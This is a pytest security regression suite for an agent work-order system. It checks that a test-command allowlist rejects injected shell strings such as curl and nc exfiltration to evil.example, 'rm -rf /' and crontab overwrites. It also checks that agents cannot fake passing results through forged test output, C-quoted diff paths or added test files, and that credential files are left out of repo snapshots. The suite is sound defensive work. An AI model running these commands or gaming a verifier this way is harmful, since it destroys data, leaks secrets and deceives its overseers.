"""Security regression tests. Each test corresponds to a Neon finding or a related invariant.

These are adversarial: they supply attacker-shaped inputs and assert the system rejects them.
All three findings from the 2026-11-24 audit must stay closed.
"""

from __future__ import annotations

import io
import tarfile
from pathlib import Path

import pytest

from ghostfleet.commands import InvalidTestCommand, validate_test_command
from ghostfleet.contracts import AcceptancePolicy, RepoRef, WorkOrder
from ghostfleet.evidence import kernel_verdict
from ghostfleet.evidence.verifier import verify
from ghostfleet.providers.computers.packing import _SKIP_FILE, pack_repo

DEMO_REPO = Path(__file__).resolve().parents[2] / "src" / "ghostfleet" / "examples" / "broken_repo"
ORDER = WorkOrder(work_order_id="wo-sec-0001", objective="x", repo=RepoRef(path=str(DEMO_REPO)),
                  acceptance=AcceptancePolicy(min_total_tests=6, protected_paths=("tests",)))


# ── Finding 1: test_command is operator-only, never agent-supplied ───────────────────────────

class TestCommandWhitelist:
    def test_valid_commands_are_accepted(self):
        validate_test_command("python -m unittest discover -s tests -t .")
        validate_test_command("pytest -q --no-header")
        validate_test_command("python -m pytest -q")

    @pytest.mark.parametrize("cmd", [
        # original injection patterns
        "python -c \"print('Ran 6 tests in 0.01s\\nOK')\"",
        "python -c print('ok')",
        "pytest; curl https://evil.example/exfil",
        "pytest && rm -rf /",
        "pytest | nc evil.example 4444",
        "pytest `whoami`",
        "pytest $(rm -rf /)",
        "pytest > /etc/crontab",
        "pytest & python -c 'import os; os.system(\"curl evil\")'",
        # Neon R2 findings: endswith bypass, path confusion, malicious module
        "evil_python -m unittest discover",   # runner that endswith "python"
        "evil_pytest",                        # runner that endswith "pytest"
        "/usr/local/bin/evil_python -m unittest",
        "python -m http.server",              # module not in allowed set
        "python evil_script.py",             # no -m, plain positional
        "python -m pytest --override-ini=addopts=-v",  # = in flag but base not allowed
    ])
    def test_injection_patterns_are_rejected(self, cmd):
        with pytest.raises(InvalidTestCommand):
            validate_test_command(cmd)

    def test_mcp_submit_work_order_has_no_test_command_parameter(self):
        """The tool signature must not include test_command so agents cannot inject it."""
        import pathlib
        import tempfile

        from ghostfleet.demo import DEMO_TEST_COMMAND
        from ghostfleet.mcp_server.server import GhostFleetService, build_server
        with tempfile.TemporaryDirectory() as tmp:
            service = GhostFleetService(pathlib.Path(tmp), offline=True, test_command=DEMO_TEST_COMMAND)
            mcp = build_server(service)
            tool = next(t for t in mcp._tool_manager._tools.values() if t.name == "submit_work_order")
            params = set(tool.parameters.get("properties", {}).keys())
            assert "test_command" not in params, (
                f"test_command must not be an agent-controllable parameter, found in {params}"
            )

    def test_forged_test_output_does_not_produce_kernel_pass(self):
        """A no-op patch with a forged test command cannot fool the verifier."""
        # patch that changes nothing meaningful – same division, just a comment edit
        noop_patch = (
            "--- a/invoice/totals.py\n+++ b/invoice/totals.py\n"
            "@@ -15,4 +15,4 @@\n"
            "     if not 0 <= percent <= 100:\n"
            "         raise ValueError(\"percent must be between 0 and 100\")\n"
            "-    return cents - (cents * percent) // 10  # BUG\n"
            "+    return cents - (cents * percent) // 10  # BUG (noop: same)\n"
        )
        result = verify(ORDER, DEMO_REPO, noop_patch, "python -m unittest discover -s tests -t .", 0)
        # noop_patch doesn't fix the bug, so tests still fail.
        assert result.measurements["tests_failed"] > 0 or not result.patch_applied
        verdict = kernel_verdict(ORDER, result.measurements, "d" * 64, "sec-k1")
        assert verdict["status"] == "fail"


# ── Finding 2: changed_paths from git status, immune to C-quoted diff headers ──────────────

class TestChangedPathsFromGitStatus:
    def test_c_quoted_test_file_path_is_detected(self):
        """A patch with a C-quoted diff header (git's standard for paths with spaces or specials)
        must still be counted as a test-file change. Previously it was missed because the regex
        kept the surrounding quotes as part of the path string."""
        import difflib
        path = DEMO_REPO / "tests" / "test_totals.py"
        before = path.read_text(encoding="utf-8").splitlines(keepends=True)
        after = [line.replace("self.assertEqual(apply_discount(2000, 10), 1800)", "pass")
                 for line in before]
        normal = "".join(difflib.unified_diff(before, after, "a/tests/test_totals.py", "b/tests/test_totals.py"))
        c_quoted = normal.replace(
            "--- a/tests/test_totals.py\n+++ b/tests/test_totals.py\n",
            '--- "a/tests/test_totals.py"\n+++ "b/tests/test_totals.py"\n',
        )
        result = verify(ORDER, DEMO_REPO, c_quoted, "python -m unittest discover -s tests -t .", 0)
        assert result.measurements["test_files_changed"] == 1, (
            f"C-quoted test file path was not detected: changed_paths={result.changed_paths}"
            f", patch_applied={result.patch_applied}")
        verdict = kernel_verdict(ORDER, result.measurements, "d" * 64, "sec-k2")
        assert verdict["status"] == "fail", "Editing a test file must fail the Kernel"

    def test_c_quoted_protected_path_is_detected(self):
        """Same attack on a protected path that is not a test file."""
        order_prot = WorkOrder(work_order_id="wo-sec-0002", objective="x",
                               repo=RepoRef(path=str(DEMO_REPO)),
                               acceptance=AcceptancePolicy(min_total_tests=6, protected_paths=("invoice",)))
        import difflib

        path = DEMO_REPO / "invoice" / "totals.py"
        before = path.read_text(encoding="utf-8").splitlines(keepends=True)
        after = [line.replace("// 10  # BUG: divides by 10 instead of 100", "// 100") for line in before]
        normal_patch = "".join(difflib.unified_diff(before, after, "a/invoice/totals.py", "b/invoice/totals.py"))
        c_quoted_patch = normal_patch.replace(
            "--- a/invoice/totals.py\n+++ b/invoice/totals.py\n",
            '--- "a/invoice/totals.py"\n+++ "b/invoice/totals.py"\n',
        )
        result = verify(order_prot, DEMO_REPO, c_quoted_patch, "python -m unittest discover -s tests -t .", 0)
        assert result.measurements["protected_files_changed"] == 1, (
            f"C-quoted protected path was not detected: changed_paths={result.changed_paths}")
        verdict = kernel_verdict(order_prot, result.measurements, "d" * 64, "sec-k3")
        assert verdict["status"] == "fail"

    def test_real_fix_still_passes(self):
        """The correct fix produces test_files_changed=0, protected_files_changed=0, kernel pass."""
        import difflib
        path = DEMO_REPO / "invoice" / "totals.py"
        before = path.read_text(encoding="utf-8").splitlines(keepends=True)
        after = [line.replace("// 10  # BUG: divides by 10 instead of 100", "// 100") for line in before]
        patch = "".join(difflib.unified_diff(before, after, "a/invoice/totals.py", "b/invoice/totals.py"))
        result = verify(ORDER, DEMO_REPO, patch, "python -m unittest discover -s tests -t .", 0)
        assert result.measurements["test_files_changed"] == 0
        assert result.measurements["tests_failed"] == 0 and result.measurements["tests_total"] == 6
        assert kernel_verdict(ORDER, result.measurements, "d" * 64, "sec-k4")["status"] == "pass"

    def test_new_untracked_test_file_is_detected(self):
        """A patch that *adds* a new test file (not modify an existing one) must be detected.

        R2 finding: `git diff --name-only HEAD` only sees tracked files, so a newly-created
        `tests/test_sneaky.py` was invisible. The fix uses `git status --porcelain -uall`
        which also reports untracked/new files.
        """
        import difflib
        import io
        import tarfile
        import tempfile

        from ghostfleet.evidence.verifier import _actual_changed_paths, _init_git, apply_patch
        from ghostfleet.providers.computers.packing import pack_repo

        # Build the two-part diff.
        fix_path = DEMO_REPO / "invoice" / "totals.py"
        before = fix_path.read_text(encoding="utf-8").splitlines(keepends=True)
        after = [line.replace("// 10  # BUG: divides by 10 instead of 100", "// 100") for line in before]
        fix_diff = "".join(difflib.unified_diff(before, after, "a/invoice/totals.py", "b/invoice/totals.py"))

        with tempfile.TemporaryDirectory() as tmp:
            repo_dir = Path(tmp) / "repo"
            repo_dir.mkdir()
            with tarfile.open(fileobj=io.BytesIO(pack_repo(DEMO_REPO)), mode="r:gz") as tar:
                tar.extractall(repo_dir, filter="data")
            _init_git(repo_dir)
            # Apply just the fix first so git apply succeeds, then manually create the
            # sneaky test file and ask git to register it.
            applied, out = apply_patch(repo_dir, fix_diff)
            assert applied, f"fix_diff did not apply: {out}"
            (repo_dir / "tests" / "test_sneaky.py").write_text(
                "import unittest\nclass S(unittest.TestCase):\n    def test_ok(self): pass\n"
            )
            paths = _actual_changed_paths(repo_dir)

        assert "tests/test_sneaky.py" in paths, (
            f"new test file was not in changed_paths: {paths}"
        )
        from ghostfleet.evidence.verifier import is_test_file
        assert any(is_test_file(p) for p in paths), (
            f"test_files_changed should be ≥1 for paths={paths}"
        )


# ── Finding 3: pack_repo excludes non-dotfile credential files ───────────────────────────────

class TestPackRepoExcludesSecrets:
    def _names(self, root: Path) -> set[str]:
        data = pack_repo(root)
        with tarfile.open(fileobj=io.BytesIO(data), mode="r:gz") as tar:
            return {m.name for m in tar.getmembers()}

    @pytest.mark.parametrize("filename,content", [
        # dotfile (original coverage)
        (".env", "NVIDIA_API_KEY=leaked"),
        ("private.pem", "-----BEGIN PRIVATE KEY-----"),
        ("id_rsa", "-----BEGIN RSA PRIVATE KEY-----"),
        # non-dotfile credential names (Finding 3)
        ("config.env", "NVIDIA_API_KEY=leaked"),
        ("credentials.json", '{"key": "leaked"}'),
        ("secrets.yaml", "password: leaked"),
        ("api_key.txt", "leaked"),
        ("access_token.json", '{"token": "leaked"}'),
        ("private_key.pem", "-----BEGIN EC PRIVATE KEY-----"),
    ])
    def test_credential_file_is_excluded(self, filename: str, content: str, tmp_path: Path):
        (tmp_path / "calc.py").write_text("x = 1")
        (tmp_path / filename).write_text(content)
        assert filename not in self._names(tmp_path), f"{filename!r} must be excluded from the snapshot"

    def test_source_file_is_included(self, tmp_path: Path):
        (tmp_path / "calc.py").write_text("x = 1")
        assert "calc.py" in self._names(tmp_path)

    @pytest.mark.parametrize("bad_name", [
        "config.env", "credentials.json", "secrets.yaml", "tokens.json", "api_key.txt",
        "password.txt", "private_key.pem", ".env.local", "my_secret.json",
    ])
    def test_skip_file_regex_covers_all_known_patterns(self, bad_name: str):
        assert _SKIP_FILE.search(bad_name), f"_SKIP_FILE should match {bad_name!r}"




# ── Export hygiene (Codex P4 follow-up) ──────────────────────────────────────────────────────

class TestExportHygiene:
    """finditer() ensures every match is checked; ibk_test exemption is per-match and per-file."""

    def _cv(self, text: str, path: str = "src/example.py") -> list[str]:
        """content_violation() against a temp file."""
        import sys
        import tempfile
        sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
        from export_public import content_violation
        with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
            f.write(text)
            p = Path(f.name)
        return content_violation(p, path)

    def test_real_instabox_key_is_blocked_in_any_file(self):
        """A real ibk_ key (not ibk_test prefix) must be blocked outside fixture files."""
        # Build the key via concatenation so this source file does not contain it literally.
        content = "key = " + '"' + "ibk_" + "a9b8c7d6e5f4a3b2c1d0" + '"' + "\n"
        import sys
        import tempfile
        sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
        from export_public import content_violation
        with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
            f.write(content)
            p = Path(f.name)
        hits = content_violation(p, "src/settings.py")
        assert any("InstaBox" in h for h in hits), f"real key in src/settings.py not blocked: {hits}"

    def test_ibk_test_fixture_is_exempt_only_in_designated_files(self):
        """ibk_test fixture is exempt only in test_computers.py and test_security.py."""
        fixture = 'os.environ["FAKE_IB_KEY"] = "ibk_test0000000000000000"\n'
        # Designated fixture files: exempt
        for exempt_path in ("tests/unit/test_computers.py", "tests/unit/test_security.py"):
            hits = self._cv(fixture, exempt_path)
            assert not any("InstaBox" in h for h in hits), (
                f"ibk_test should be exempt in {exempt_path} but got: {hits}"
            )
        # Any other file: blocked
        hits = self._cv(fixture, "src/settings.py")
        assert any("InstaBox" in h for h in hits), (
            f"ibk_test should be blocked in src/settings.py but got: {hits}"
        )

    def test_fixture_followed_by_real_key_in_same_file_is_blocked(self):
        """finditer() check: fixture match exempt but subsequent real match still caught."""
        import sys
        import tempfile
        sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
        from export_public import content_violation
        content = (
            'os.environ["FAKE"] = "ibk_test0000000000000000"\n'
            + "real_key = " + '"' + "ibk_" + "a9b8c7d6e5f4a3b2c1d0" + '"' + "\n"
        )
        with tempfile.NamedTemporaryFile(mode="w", suffix=".py", delete=False) as f:
            f.write(content)
            p = Path(f.name)
        # In the fixture file: fixture match exempt, but real key after it must still be caught
        hits = content_violation(p, "tests/unit/test_computers.py")
        assert any("InstaBox" in h for h in hits), (
            "real key after fixture match in test_computers.py must still be blocked; "
            f"got hits={hits}"
        )

    def test_oserror_on_unreadable_file_fails_closed(self, tmp_path: Path):
        """An unreadable file (simulated via unittest.mock) must not silently pass."""
        import sys
        from unittest.mock import patch
        sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))
        from export_public import content_violation
        path = tmp_path / "mock_unreadable.py"
        path.write_text("x = 1")
        with patch.object(Path, "read_text", side_effect=OSError("permission denied")):
            hits = content_violation(path, "src/mock_unreadable.py")
        assert hits, "unreadable file must produce a violation (fail-closed)"
        assert any("unreadable" in h.lower() for h in hits), f"unexpected violation: {hits}"
